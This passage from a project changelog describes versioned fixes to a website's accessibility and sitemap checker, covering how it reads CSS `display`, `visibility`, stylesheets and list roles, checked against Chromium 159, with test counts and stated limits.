- a link or button named with `aria-label` or `aria-labelledby` doesn't contain the words it
  shows (WCAG 2.5.3 "label in name": voice-control users say what they see, "click Menu").
  Compared as whole words, ignoring case and punctuation. Text that is `aria-hidden` still
  counts as seen (it is hidden from screen readers, not from eyes); images, `hidden` elements
  and icons or single letters (`‹`, `☰`, `B`) are left out;
- a `<ul>`, `<ol>` or `<menu>` holds anything but `<li>` (or `<script>`/`<template>`), an
  `<li>` in one has a `role` other than `listitem` (it stops being a list item, so a screen
  reader announces an empty list), or an `<li>` sits outside any list. A list with its own
  role (`role="tablist"` with `role="tab"` items) is left to that role.

On the homepage these are notes only (owner-approved page). What they found there on 0.5.281:
the Menu button (`aria-label="Toggle navigation"`), the logo link (`aria-label="Boats N Hoes
home"` on "B" + "BOATS N HOES") and the six carousel slides (`<li role="group">`).

### Sitemap and robots.txt (0.5.281, `sitemap-v1`)

Tested in software only. The site now has `sitemap.xml` (the list of pages search engines are
asked to index) and `robots.txt` (which points crawlers to it). `static` (so CI, on every
push) fails when:

- a public page is missing from the sitemap, or the sitemap lists an address no page has
  (a page moved or removed), lists one twice, or lists one that isn't `https://` on the site
  itself, or carries `?` or `#`;
- the sitemap lists a page that asks not to be indexed (`<meta name="robots"
  content="noindex">`: today the thanks, meme-thanks and 404 pages);
- a page's `<link rel="canonical">` names an address other than its own;
- the sitemap isn't a plain sitemaps.org `<urlset>` (no DOCTYPE, under 1 MB);
- `robots.txt` is missing, is over 500 KiB, has no `Sitemap: https://boatsnhoes.meme/sitemap.xml`
  line, or stops crawlers fetching a listed page: crawlers without a group of their own
  (`User-agent: *`) or Googlebot, Bingbot, Applebot or DuckDuckBot, each of which follows its
  own group when the file has one. Another crawler kept out by its own group (an AI crawler,
  say) is only a note, since that can be a choice.

Since `robots-rfc-v1` (0.5.285) robots.txt is read by `app/robots_rules.py`, the way RFC 9309
says crawlers read it: the longest matching rule wins (Allow on a tie), `*` and a final `$`
are wildcards, groups naming the same crawler are combined. Until then Python's
`urllib.robotparser` read it, and its answer depended on the Python version: on 3.11 and 3.12
(CI runs 3.11) the first matching rule won and `*`/`$` were plain characters, so
`Disallow: /*` passed while it blocks every page for Google.

Since `netlify-config-v1` (0.5.286) `app/netlify_rules.py` reads `_redirects` and
`netlify.toml` the way Netlify does (`python -m app.netlify_rules` runs it on its own): the
first rule that matches wins and `_redirects` is read first, and a rule without
`force = true` (`!` in `_redirects`) doesn't apply where a file exists. So each private folder
(`docs/`, `prototype/`, `prompts/`, `.github/`) must be hidden by the first rule that could
match any path in it, and that rule must be exactly `/<folder>/*`, `status = 404`,
`force = true`, with no `conditions`, `query` or `signed`, showing a plain page outside the
private folders (like `/404.html`). `netlify.toml` may not set any of the six security
headers (they live in `_headers`, where they're checked; Netlify doesn't say how the two
combine), must publish `.`, may not change publish, redirects or headers per context, and
may not set up edge functions, which run before redirects. Until then the check took any 404
rule ending in `/*` as hiding its folder, so a rule without `force` (every real file still
served), a rule above it, or a deleted rule all passed.

With neither file there it is only a note. `live` now also asks for `/robots.txt` and
`/sitemap.xml` (200 with the `_headers` values).

    python -m app.sitemap_check          # the same check on its own

No `lastmod` dates: a date nobody updates is worse than none. Not run against the live site
from here (this sandbox can't reach it); the next Monday `site-check` run is the first.

### A box `display` makes a list item, read as a list item (0.5.336, `aria-v28`)

Tested in software, and every answer checked against Chromium 159's accessibility tree at two window
sizes; no screen reader. 0.5.335 wrote down that "a `display` that makes a box other than an `<li>` a
list item (`display: list-item`, or `inherit` from an `<li>`) gives it Chromium's `listitem` role; the
checker still reads the tag". Until this pass `<div role="list">` holding `<div
style="display:list-item">` items got a false "announces it empty", and a menu holding such a box was
called empty instead of holding the wrong kind of item. No page on this site uses a list-item
`display`, so its findings are unchanged.

- **Asked the real thing first.** Probes in Chromium 159 over every HTML tag (and two it doesn't know)
  in five places: any `list-item` display (`list-item`, `inline list-item`, `list-item block`,
  `flow-root list-item`, `inherit` from an `<li>` or another list-item box) makes a `listitem` of a
  `<div>`, `<span>`, `<pre>`, `<b>`, `<i>`, `<small>`, about thirty more tags and any unknown or custom
  tag, in any place (no list needed), when no role word Chromium uses is written. A tag with a role of
  its own (`<p>`, `<nav>`), a word of Chromium's own (`<label>`, `<abbr>`) or a `generic` Chromium gives
  on purpose (`<a>` with no `href`, an unnamed `<section>`, a `<summary>` outside a `<details>`, an
  `<aside>` in an `<article>` or `<nav>`) keeps it. `role="generic"` and a plain `role="none"` win; an
  unnamed `role="region"`, a `role="none"` undone by focus or a global attribute, and an orphaned
  `role="option"` leave the box to decide. A list, menu or list box holds such boxes as `listitem`
  items.
- **Fixed** (`app/aria_check.py`, standard library only): `box_item` and the tag list
  `_BOX_ITEM_TAGS` (unknown tags: anything not in `T.HTML_ELEMENTS` and five obsolete tags);
  `chromium_role` answers `listitem` for such a box, and `_owned_roles` counts one as a `listitem`
  when it reads items the way Chromium does (called without the owner map, the old axe-core answer
  stays). It reads `box_display`, so a stylesheet, `@media` and `inherit` count.

**Checked against Chromium:** new `tests/make_list_item_box_chromium.py` (reusing the sheet
recorder's page and the role recorder): 1,639 pages (1,339 by hand, 300 from a fixed seed), each at
both widths, 6,234 elements with an id per width, plus the items each list, menu or list box holds,
in about 30 seconds (`tests/list_item_box_chromium.json`). The checker agrees with Chromium on whether
every recorded element is a `listitem` (9,166 answers, the 24 written down below aside), and on the
whole role of every element on the generated pages. 0.5.335's reading: **1,263** wrong on 563 pages.
Two fresh runs of 600 pages each (seeds 336001 and 336002, not kept): **0 of 8,540** and **0 of
8,524** roles wrong (0.5.335's reading: 549 and 574).

**Proof:** `tests/test_aria_list_item_box.py`, 45 tests: the record is whole, from Chromium 159 and
made by its recorder, the generator is seeded, the sweep covers every tag in every place, the
generated pages use what they are about; Chromium's own answers for the hand pages (tags, places, role
words, every `display`, `inherit`, a sheet per width) and what its lists hold; every element at both
widths; the generated pages in full; 0.5.335's reading gets exactly 1,263 wrong again; every list,
menu or list box on the container pages says "holds no" exactly when Chromium's holds nothing and
names a `listitem` box where another kind is needed; `box_item` case by case; the tag lists; the five
answers `tests/test_aria_sheets.py` pinned in 0.5.335 now match (that test now checks they do); the
command line names `aria-v28`; and every site page's findings are the same with and without
`box_item`. Deliberate breaks of the fix: **12 of 13 caught** (the 13th, reading the box before the
tag roles, changes nothing: no tag is in both lists).

**Not checked (honest limits):** Firefox and Safari weren't asked, and no screen reader was run. A
`<template>` or `<datalist>` a `display` draws: the checker never shows a `<template>` and reads a
`<datalist>` as a `listbox`, while Chromium shows both (a drawn `<datalist>` is `generic`, or
`listitem` as a list item; 12 elements in the record, pinned by a test). A `<p>` (or another tag
Chromium names but axe-core doesn't) between a list and a box item: Chromium's list holds the
`paragraph`, while the list's items are still read the axe-core way there, so the checker finds the
box item inside and says nothing (one hand page, pinned). The `<ul>` rule that a list may hold only
`<li>` items is HTML's rule and still names a `<div>` there, list item or not.

### Stylesheets in the accessibility tree: the phone menu read per width (0.5.335, `aria-v27`)

Tested in software, and every answer checked against Chromium 159's accessibility tree at two window
sizes; no screen reader. 0.5.329 to 0.5.334 wrote down that "`aria_check` still reads no
stylesheets (only `a11y_check` does, for the Tab order)". Until this pass a `display: none` or
`visibility: hidden` that came from a `<style>` or a stylesheet, not the `style` attribute, was read
as shown: on this site the closed phone menu's links (`.links{display:none}` under 760 px) and the
Menu button on a laptop (`.menu{display:none}`) counted as reaching a screen reader at every width.

- **Asked the real thing first.** 39 hand pages in Chromium 159 at 1280 x 720 and 390 x 844, kept as
  the hand part of the record: a sheet's `display: none` or `visibility: hidden` hides an element (and,
  for `display`, all it holds) exactly as the same declaration in `style` does; CSS's order holds
  (`!important` in `style`, then `!important` in a sheet, then `style`, then a sheet; between sheet
  rules the higher specificity, then the later rule); `@media` decides per window (`print` never); a
  sheet's `display: block` shows a `hidden` element, but not past `[hidden]{display:none !important}`;
  `revert` in a sheet goes past `hidden`, `revert-layer` doesn't; `revert-layer` in `style` goes back
  to the sheet.
- **Fixed** (`app/aria_check.py`, standard library only): `cascade` (moved from
  `a11y_check._declared`, which now points at it) and `author_display`; `not_drawn` and `box_display`
  read `author_display`, `declared_visibility` reads the sheets' `visibility` too. The rules and
  their `@media` are read by `a11y_check.apply_sheets`, which puts each winner on the element, so
  with no sheets applied nothing changes (every earlier record keeps its answers). The site check
  (`a11y_check`) already applies the sheets at both widths around its `aria` check; the command line
  (`python -m app.aria_check`) now reads each page's `<style>`s and local stylesheets too
  (`check_page_sheets`), at both widths, and marks a finding that only one width has with
  `(at 390 px wide)`; a stylesheet that isn't a local file is named on stderr.

**Checked against Chromium:** new `tests/make_sheet_ax_chromium.py` (reusing the role recorder of
`make_tag_roles_chromium.py`): 339 pages (39 by hand, 300 from a fixed seed), each at both widths,
2,287 elements with an id per width, in about 5 seconds; two runs gave the same file byte for byte
(`tests/sheet_ax_chromium.json`). `--seed`, `--count` and `--out` make a fresh run. The checker
matches Chromium on **all 3,891** element-and-width answers it models. 0.5.334's reading (no sheets):
**367** wrong on 114 pages. Two fresh runs of 600 pages each (seeds 335001 and 335002, not kept):
**0 of 6,775** and **0 of 7,214** modelled answers wrong (0.5.334's reading: 715 and 683).

**Proof:** `tests/test_aria_sheets.py`, 43 tests: the record is whole, from Chromium 159 and made by
its recorder, the generator is seeded, and `@media` really differs between the widths; every page's
parents match; Chromium's own answers for the hand pages (the phone menu, the order between `style`
and sheets and between sheet rules, `hidden` and a closed `<dialog>` against a sheet); every element
at both widths; 0.5.334's reading gets exactly 367 wrong again; reading the laptop width alone is
wrong on the phone; the cascade case by case; `a11y_check` uses the same cascade; with no sheets
applied `author_display` is `inline_display`; a finding one width has is marked, one both have is
not, and no sheet values are left behind; the site check's `aria` findings follow the sheets; the
command line reads a local stylesheet, names a remote one and keeps its exit codes; and on the real
site the Menu button is out of the tree on a laptop and the menu links on a phone, while every page's
findings stay what 0.5.334 printed. Deliberate breaks of the fix: **12 of 12 caught**.

**Not checked (honest limits):** Firefox and Safari weren't asked, and no screen reader was run. A
`display` that makes a box other than an `<li>` a list item (`display: list-item`, or `inherit` from
an `<li>`) gives it Chromium's `listitem` role; the checker still read the tag, in `style` as in a
sheet (5 answers in the record, read since 0.5.336, `aria-v28`). `float` and `position` (which `a11y_check` reads
for the Tab order since 0.5.333) aren't read here for `hidden="until-found"`. The selectors and
`@media` features `apply_sheets` skips (`:not()`, `+`, `~`, `@supports`, ...) are skipped here too.

### `visibility` in the accessibility tree: what screen readers are told (0.5.334, `aria-v26`)

Tested in software, and every answer checked against Chromium 159's accessibility tree; no screen
reader. 0.5.331 and 0.5.332 wrote down that "`aria_check`'s own `visibility` reading (for the
accessibility tree: the `style` attribute, the element itself, no inheritance) is unchanged".
Until this pass `aria_check` hid an element when `visibility:hidden` or `collapse` appeared anywhere
in its own `style` (so `visibility:hidden;visibility:visible` hid it too) and never hid what such an
element holds.

- **Asked the real thing first.** 51 hand pages in Chromium 159, kept as the hand part of the record:
  `visibility` is inherited, so what a hidden element holds is left out of the tree too, unless it
  says `visibility: visible` itself; `inherit`, `unset`, `revert`, `revert-layer` and an invalid value
  take the parent's value, `initial` is `visible`; the last valid declaration wins, `!important`
  first, escapes and comments read as CSS reads them; SVG elements read their own `visibility`
  attribute (`style` beats it, `revert-layer` goes back to it, `!important` makes it invalid), HTML
  ignores it; `aria-hidden="false"` and focus don't bring a hidden element back; and a hidden element
  is looked through: a visible list item in a hidden wrapper is still the list's item, and a visible
  named `<g>` in a hidden `<g>` still makes its `<svg>` an `SvgRoot`, not an image.
- **Fixed** (`app/aria_check.py`, standard library only): `declared_visibility`,
  `computed_visibility` (a loop up the page, not recursion), `invisible` and `_svg_visibility_attr`;
  `_hidden_here` asks `invisible` for the element itself; `_svg_something_kept` and `_owned_roles`
  look through an element hidden by `visibility` instead of skipping what it holds. The unused
  `_STYLE_WS` is gone.

**Checked against Chromium:** new `tests/make_visibility_ax_chromium.py` (reusing the role recorder of
`make_tag_roles_chromium.py`): 351 pages (51 by hand, 300 from a fixed seed), 2,025 elements with an
id, in about 3 seconds; two runs gave the same file byte for byte (`tests/visibility_ax_chromium.json`).
`--seed`, `--count` and `--out` make a fresh run. The checker matches Chromium on **all 1,671**
elements it models (every element but each page's label `L` and the one not-modelled page). 0.5.333's
reading: **322** wrong on 158 pages. Two fresh runs of 600 pages each (seeds 334001 and 334002, not
kept): **0 of 3,617** and **0 of 3,273** wrong (0.5.333's reading: 754 and 732).

**Proof:** `tests/test_aria_visibility.py`, 44 tests: the record is whole, from Chromium 159 and made
by its recorder, and the generator is seeded; every page's elements and parents match; Chromium's own
answers for the hand pages; a fixture that puts back 0.5.333's reading gets exactly 322 wrong again;
looking through is needed (switching it off breaks the SVG and list pages); each value in `style`, the
CSS-wide words under a hidden parent, inheritance through many levels, SVG's attribute (escapes,
comments, `!important`, `<foreignObject>`), `revert-layer`, the other reasons still hiding what's
inside, a 5,000-deep page; `aria_check` and `a11y_check` give the same `visibility` for every recorded
element (no stylesheets there); the findings on the looked-through pages; and the real site uses no
`visibility` and gets the same findings with the old and new reading. Deliberate breaks of the fix:
**13 of 13 caught** (at first 12: SVG's attribute keeping a comment got through, so one more hand page
was recorded in Chromium).

**Not checked (honest limits):** Firefox and Safari weren't asked, and no screen reader was run.
`aria_check` still read no stylesheets (read since 0.5.335, `aria-v27`). A `visibility:
visible` cell in a hidden table row turns Chromium's table into a layout table (`LayoutTable`); the
checker still says `table` and `cell` (one hand page pins Chromium's answer). The message that a
`<div>`, `<span>` or SVG element with no role can't be named doesn't look at whether it is hidden
(unchanged, and not about `visibility`).

### Floated and positioned boxes, and table tags outside a table (0.5.333, `display-v3`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
0.5.330 wrote down two limits: "`position: absolute` and `float` also make a box a block and aren't
read" and "a `<td>` outside a table is dropped by HTML's parser but kept here".

- **Asked the real thing first.** A probe in Chromium 159 (24 pages, kept as the hand part of the
  record): `float: left`, `right`, `inline-start` or `inline-end` and `position: absolute` or
  `fixed` make a box block-level, on an HTML element or a `<math>`, so a `display: table-column`
  box draws its links again and an inline `hidden="until-found"` span hides them. `float: none`,
  `position: relative` and `sticky` don't. Read with `display`'s cascade (last valid value wins,
  `!important` first, escapes and comments, stylesheets); neither property is inherited. Start tags
  for table parts (`<td>`, `<th>`, `<tr>`, `<caption>`, `<thead>`, `<tbody>`, `<tfoot>`,
  `<colgroup>`, `<col>`) with no `<table>` open, `<frame>`, and `<head>` in the body are dropped by
  the parser (inside a `<select>` and a MathML `<mi>` too), with their `id` and `tabindex`.
- **Fixed** (`app/a11y_check.py`, standard library only): `computed_float`, `computed_position` and
  `out_of_flow`, asked first by `_blockified`; `apply_sheets` also puts each element's winning sheet
  `float` and `position` on `Node.sheet_flow` (its answer is unchanged); the parser's
  `_dropped_in_body` skips the start tags above.

**Checked against Chromium:** new `tests/make_display_flow_chromium.py` reuses the Tab-stop recorder:
324 pages (24 by hand, 300 from a fixed seed), 1,495 elements, 504 Tab stops, in about 20 seconds;
two runs gave the same file byte for byte (`tests/display_flow_chromium.json`). `--seed`, `--count`
and `--out` make a fresh run. The checker matches Chromium on **all 1,495** elements, the Tab order
of every page and the parent of every element. 0.5.332's code: **204** wrong on 132 pages. Two fresh
runs of 600 pages each (seeds 333001 and 333002, not kept): **0 of 2,848** and **0 of 2,918** wrong.

**Proof:** `tests/test_a11y_display_flow.py`, 413 tests: the record is whole, from Chromium 159 and
made by its recorder; no generated page puts a table tag inside a `<table>`; every page's Tab order
and every hand page's elements and parents match; a fixture that switches the pass off gets exactly
204 wrong again, and each half is needed; `float` and `position` values, `inherit`, stylesheets
(`!important`, `revert-layer`, a second `apply_sheets` at another width), `<math>` read and SVG not,
`display: contents`, `<details>`, `display: inherit`, a 3,000-deep page; every dropped tag, the real
`<head>` kept and a second one dropped, tags kept inside a `<table>` or `<template>`, a dropped
`<caption>` no longer shielding an open `<button>`; and the real site's Tab order the same at both
widths with the pass on and off. Deliberate breaks of the fix: **13 of 13 caught**.

**Not checked (honest limits):** Firefox and Safari weren't asked. Inside an open `<table>` the
table modes that move, close or add cells and rows still aren't modelled; `<body>`, `<html>` and
`<frameset>` start tags in the body aren't either. The root element's own blockification isn't read.
An open popover (the browser's sheet positions it) needs a script, so it isn't read.

### A second `visibility` record: SVG's attribute, `revert-layer` and radio arrow keys (0.5.332, `visibility-v2`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Two sessions took the same limit ("`visibility` still isn't read") at the same time. The first
one's work shipped as 0.5.331 (`visibility-v1`, below, stylesheets included); this one recorded its
own pages, and 0.5.331 read **9 of its 1,638** elements wrong. This pass keeps 0.5.331's code,
record and tests, and adds what the second record showed.

- **Asked the real thing first.** Two probes in Chromium 159 (33 pages, kept as the hand part of
  the record) showed, beyond what 0.5.331 reads: SVG's `visibility` attribute is read as CSS reads
  it (`visibility="hid\64 en"` and `visibility="hidden /*x*/"` hide; `hidden !important` is
  invalid there); `revert-layer` in an SVG element's `style` goes back to its own attribute, while
  `revert` goes past it to the parent's value (the same as `display-v2` found for `display`); and,
  by hand (ArrowDown from the checked radio), the arrow keys of a radio group skip a radio hidden
  by `visibility`, on it or on a box around it.
- **Fixed** (`app/a11y_check.py`, standard library only): `_svg_visibility_attr` strips comments
  and reads escapes like `_svg_display_attr`; `declared_visibility` falls back to the attribute on
  `revert-layer` too; `keyboard_stop` skips an `invisible` radio. Nothing else changed.

**Checked against Chromium:** new `tests/make_visibility_tab_stops_chromium.py` reuses the Tab-stop
recorder: 333 pages (33 by hand, 300 from a fixed seed), 1,638 elements, 458 Tab stops, in about 20
seconds; two runs compared gave the same file byte for byte (`tests/visibility_tab_stops_chromium.json`).
`--seed`, `--count` and `--out` make a fresh run. The checker matches Chromium on **all 1,638**
elements and the Tab order of every page, and still on all of 0.5.331's record. The real 0.5.331
file: **9** wrong on 7 pages (all SVG); the real 0.5.330 file: **394** on 212. Two fresh runs of 600
pages each (other seeds, not kept): **0 of 3,105** and **0 of 3,037** wrong (0.5.331: 27 and 28).

**Proof:** `tests/test_a11y_visibility_tab_stops.py`, 53 tests: the record is whole, from Chromium
159, made by its recorder; a fresh seed makes other pages; the one hidden `<video>` page pinned
(Tab skips it, `focus()` takes it); the parser builds Chromium's pages; every element and every
Tab order; Shift+Tab backwards; all 33 hand pages; exactly 394 wrong with `visibility` off and 9
with 0.5.331's SVG reading; the `style` attribute read like CSS; what computes hidden (HTML, SVG's
attribute and keywords, MathML, HTML inside SVG); `<area>`; `<details>`; a hidden checked radio;
the arrow keys; `hidden`, `inert` and `disabled` still winning; no site page using `visibility`.
Deliberate breaks: **13 of 13** caught before the join and **5 of 5** of the new rules after it.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. The
arrow-key rule rests on two hand-checked pages, not a recorded set. 0.5.331's limits stand
(`element.focus()` on a hidden `<video controls>`, a hidden `contenteditable` box with controls
inside, `aria_check`'s own `visibility` reading, read since 0.5.334: `aria-v26`).

### `visibility` in the Tab order (0.5.331, `visibility-v1`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Closes the limit 0.5.328 to 0.5.330 wrote down: "`visibility` still isn't read".

- **What was wrong.** A link with `visibility: hidden`, or inside a box with it, counted as a Tab
  stop; Chromium skips it. No site page uses `visibility` today, so the site's answer doesn't
  change; a future "hide this until a button is pressed" box would have been read wrong.
- **Asked the real thing first.** About 50 probe pages in Chromium 159 pinned the rules:
  `visibility: hidden` or `collapse` takes the element out of the Tab order, but nothing else:
  `visibility` is inherited, and `visible` on an element inside brings that one back (unlike
  `display: none`). `inherit`, `unset` and `revert` take the parent's value, `initial` is `visible`;
  the last valid declaration wins, `!important` first; `vis/**/ibility` is no property. Stylesheets
  count, with the cascade `display` already used. SVG elements read their own `visibility`
  attribute (style and sheets beat it); HTML and MathML ignore it. An `<area>` follows its image's
  `visibility`, not its own. A hidden checked radio leaves its group as if nothing were checked.
- **Fixed** (`app/a11y_check.py`, standard library only): `declared_visibility`,
  `computed_visibility` (a loop up the page, so a very deep page can't overflow), `invisible`, used
  by `tab_stop` (an `<area>` asks its image). `apply_sheets` now also puts each element's winning
  sheet `visibility` on `Node.sheet_vis` and counts those rules (`visibility_read`,
  `visibility_skipped`); `_declared` is the cascade `declared_display` used, shared.
  `aria_check.css_decl` is `display_decl`'s reader for any one property (its `display` answers are
  unchanged, a test checks); `visibility_decl` and `VISIBILITY_VALUES` are new.

**Checked against Chromium:** new `tests/make_visibility_chromium.py` reuses the Tab-stop recorder:
348 pages (48 by hand, 300 from a fixed seed), 1,438 elements, 327 Tab stops, in about 18 seconds;
two runs compared gave the same file byte for byte (`tests/visibility_chromium.json`). The checker matches
Chromium on **all 1,438** elements and the Tab order of every page. Without the pass (what 0.5.330
did): **522** wrong on **259** pages. Two fresh runs of 600 pages each (other seeds, not kept):
**0 of 2,558** and **0 of 2,661** wrong.

**Proof:** `tests/test_a11y_visibility.py`, 90 tests: the record is whole, from Chromium 159, made
by its recorder, every sheet rule read, nothing it writes down as not modelled; the parser builds
Chromium's pages; all 48 hand pages one by one; the generated pages; every element; exactly 522
wrong with the pass off; Shift+Tab backwards; each value under a hidden parent; `!important`, the
last valid one, comments and escapes; SVG's attribute and what beats it; HTML and MathML ignoring
it; the cascade with sheets and `revert-layer`; `<area>`, radios, `<details>`, `display: none`;
a 3,000-deep page; `apply_sheets`' counts; `display_decl` unchanged; the site's Tab order the same
with the pass on and off at both widths. One existing test was changed: `apply_sheets`' answer has
two more keys (`test_skipped_rules_are_counted`). Deliberate breaks: **9 of 9** caught (`collapse`
read as visible, SVG's attribute ignored, HTML reading it, an `<area>` reading its own, `initial`
read as hidden, sheets ignored, `revert` read as visible, no inheritance, a `<summary>` exempted).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. Only
the Tab order is modelled: `element.focus()` still takes a `<video controls>` with `visibility:
hidden` (recorded, a test keeps it). A `contenteditable` box hidden by `visibility` with a visible
`<button>`, `<select>` or `tabindex` element inside sends Tab to no element at all (the recorder
stops there), so that case isn't modelled and no recorded page has it. Whether the arrow keys reach
a hidden radio in its group wasn't recorded (read since 0.5.332, above: they skip it). `aria_check`'s own reading of `visibility` (for the
accessibility tree: the `style` attribute, the element itself) is unchanged (read since 0.5.334, `aria-v26`).
### `display` read further: columns, dialogs, maths, `<details>`, and two parser rules (0.5.330, `display-v2`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Two sessions took the same limit (0.5.327's "`display:none` in `style` still doesn't take anything
out of the Tab order") at the same time. The first one's work shipped as 0.5.328 (`display-v1`,
below); this one recorded a wider set of pages, and 0.5.328 read **58 of its 2,085** elements wrong
(and put 10 under the wrong parent). This pass keeps 0.5.328's code, record and tests, and adds what
the second record showed. 0.5.329 (stylesheets, below) shipped in between and changed none of these
answers; this pass reads its cascade too (`declared_display`, `_box_display`).

- **Asked the real thing first.** Probes in Chromium 159 (289 pages, kept as the hand
  part of the new record) found, beyond what 0.5.328 reads:
  - `display: table-column` draws nothing it holds (the element itself is still a stop) and
    `table-column-group` only its columns, looking through `display: contents`; a `<button>`, a
    `<fieldset>` and a fieldset's first `<legend>` draw what they hold whatever `display` says, and
    they, form fields and replaced elements are never a column group's columns; a `<col>` is drawn
    only as a column (`display: block` on one takes it out); a `<details>` that is a column or
    column group loses its built-in summary too;
  - a `<dialog>` is always block-level (the browser's sheet positions it), so a column or an inline
    box there is a block; so is an HTML box or a `<math>` right inside MathML drawn as maths (an
    `<mtext>` with no `display` of its own), or inside a flex or grid MathML box;
  - what a `<details>` holds (but its summary) sits in the details' content slot, a block: it's never
    a flex item of the details, a column-group details draws none of it, and `display: inherit`
    there is `block`; elsewhere `display: inherit` takes the parent's computed `display`;
  - SVG's `display` attribute is read as CSS reads a value (comments and escapes too), and
    `style="display:revert-layer"` falls back to it (`revert` doesn't); an `<svg>` right inside a
    `<foreignObject>` is an outer one, so `display: contents` on it works like `none`;
  - the HTML parser: a `<button>` start tag closes an open `<button>` unless a table cell,
    `<object>`, `<marquee>` or an SVG or MathML doorway sits between them, and an `<li>` closes an
    open `<li>` unless one of the parser's "special" elements (a `<ul>`, `<section>`, `<button>`, a
    table cell, a `<foreignObject>`, ...; not `<address>`, `<div>` or `<p>`) sits between them.
- **Found (0.5.328 and 0.5.329)**, with the real 0.5.328 and 0.5.329 checkers against the new
  record: **58 of 2,085** elements on **52 of 589** pages got the wrong Tab answer, and **10** sat
  under the wrong parent, both times. (The real 0.5.327 file: 388 on 278 pages.)
- **Fixed** (`app/a11y_check.py`, `display-v2`, standard library only): `drawn_box` (the box an
  element draws with, made block-level by `_blockified`, which now knows `<dialog>`, maths and the
  `<details>` slot), `_html_display` (`<col>`, `<colgroup>`, `display: inherit`), `_columns_hide`
  with `_keeps_inside` and `_NOT_COLUMNS` in `display_none`'s walk up, `_outer_svg`, SVG's attribute
  read through `aria_check`'s CSS unescaping, and in the parser `_open_in_scope` and `_open_li`.
  `hides_contents` reads `drawn_box`; the unused `_box_parent` is gone. `aria_check` is unchanged.

**Checked against Chromium:** new `tests/make_display_more_tab_stops_chromium.py` reuses
`tests/make_tab_stops_chromium.py`'s recorder with pages of its own: zero to two wrappers (a
`<div>`, `<span>`, closed or open `<dialog>`, `<datalist>`, `hidden` or `until-found` box,
`<button>`, `<fieldset>`, rendered `<legend>`, `<li>`, open `<details>`, an SVG `<g>` or
`<foreignObject>`, a MathML `<mtext>`), each with a `display` in `style` or none, holding one to
four targets, each with a `display` of its own or none. 589 pages (289 by hand, 300 from a fixed
seed), 2,085 elements, 659 Tab stops, in about 30 seconds; twice gave the same file byte for byte
(`tests/display_more_tab_stops_chromium.json`). The checker now matches Chromium on **all 2,085**,
in Tab order and parent, and still on all 1,635 of 0.5.328's record (and on 0.5.329's). Six runs of 600 new pages
(seeds not used while writing the fix, not kept), three from each record's generator: **0 of
8,543** and **0 of 7,768** Tab answers wrong, 0 parents wrong. Earlier fresh runs were what found
the `<dialog>`, maths, `<details>`-slot, column-group-control and `<math>`-in-maths rules, so they
don't count as fresh.

**Proof:** `tests/test_a11y_display_more_tab_stops.py`, 422 tests: the record is whole, from
Chromium 159, and its pages are the generator's; the parser builds Chromium's page and finds every
element; the checker matches Chromium on every page, in order, and on every element; the first
display record still matches; all 289 hand pages one by one; with `display-v2` switched off (a
fixture), 55 elements on 50 pages come back wrong (the real 0.5.328 and 0.5.329 files: 58 on 52, the 3 more being
SVG's attribute read without comments or escapes and `revert-layer`, which the fixture can't switch
off) and a column shows what it holds again; 70 single rules against the record; SVG's `display`
attribute read as CSS; `style` beating it and `revert-layer` falling back to it; MathML reading no
attribute; flex and grid items made block-level; `display: inherit` inside a `<details>`; `<col>`
defaults; outer and nested `<svg>`; seven `<button>`-in-`<button>` and ten `<li>`-in-`<li>` parser
cases, each checked against the record too; `aria_check`'s until-found reading unchanged. No
existing test was changed. Deliberate breaks of the fix: **28 of 28 caught**; at first one (a
`<details>` column losing its built-in summary) got through, so two more hand pages were recorded
in Chromium.

**The real site** gives the same answer: `a11y_check` 12 pass, 17 notes, 0 failures, printing
exactly what 0.5.329 printed (at both widths), and `python -m app.aria_check` prints exactly what it printed before
on all 11 pages.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked.
`visibility` still isn't read. Written down, not modelled: an `<em>` (or another formatting tag)
left open when an `<li>` closes an `<li>` is copied into the new one by the parser (Chromium's "reconstruct the active
formatting elements"); a `<td>` outside a table is dropped by HTML's parser but kept here;
`position: absolute` and `float` also make a box block-level and aren't read; a column group inside
MathML below the `<math>` wasn't recorded.

### `display` from stylesheets, at a laptop width and a phone width (0.5.329, `sheet-display-v1`)

Tested in software, and every answer checked against the Tab key in Chromium 159; no screen reader.
Closes the limit 0.5.328 wrote down: "a `.hidden { display: none }` class still leaves a link a Tab
stop here".

- **Why it mattered on this site.** `site.css` hides the Menu button on a wide screen
  (`.menu{display:none}`) and the menu links on a phone (`.links{display:none}` at 760 px and below);
  the homepage does the same at 620 px. The checker read neither, so its Tab order held both the
  button and the links at every width: 18 of the 24 site page-and-width Tab orders didn't match
  Chromium.
- **Asked the real thing first.** 71 hand pages, each opened at 1280 x 720 and 390 x 844, pinned the
  rules: `!important` in `style` wins, then `!important` in a sheet, then `style`, then a sheet;
  between sheet rules the higher specificity, then the later rule. Any sheet rule beats `hidden` (a
  sheet's `display: block` shows a `hidden` element; `[hidden]{display:none !important}` beats
  `style="display:block"`) and the browser's own rules for `<dialog>` and `<datalist>`. `revert` in
  `style` skips the sheets; `revert-layer` in `style` goes back to the sheets' value (it doesn't skip
  them). `dis/**/play` is no `display` (a comment splits the word). SVG's `display` attribute loses
  to any sheet rule.
- **Fixed** (`app/a11y_check.py`, standard library only): `page_sheet_rules` (every `<style>` and
  local `<link rel="stylesheet">` in page order, a `media` attribute kept, nothing inside a
  `<template>`), `apply_sheets` (puts each element's winning sheet `display` on `Node.sheet` for one
  window size), `media_applies` (`min-width`/`max-width`/`width` in px or em, `orientation`,
  `all`/`screen`/`print`, `not`/`only`, comma lists, nested `@media`, and the untouched window's
  `prefers-reduced-motion`, `prefers-color-scheme` and `forced-colors`), a selector reader
  (`_display_selector`: tags, classes, ids, `[a]`, `[a=v]`, descendant and `>`, `:root`,
  `:first-child`, `:last-child`, `:link`; `:hover`, `:active`, `:visited`, the `:focus` ones and
  pseudo-elements never match the page at rest), `declared_display` and `_box_display`, which the
  `display-v1` code now uses in place of the `style` attribute alone. `aria_check.display_decl` is
  `inline_display`'s reader split out so a sheet rule's text is read the same way. `parse_css` keeps
  a rule's text as written (`Rule.raw`, comments read as a space); its `decls` are unchanged.
- **The site check runs at both widths.** The checks that need the Tab order (the skip link,
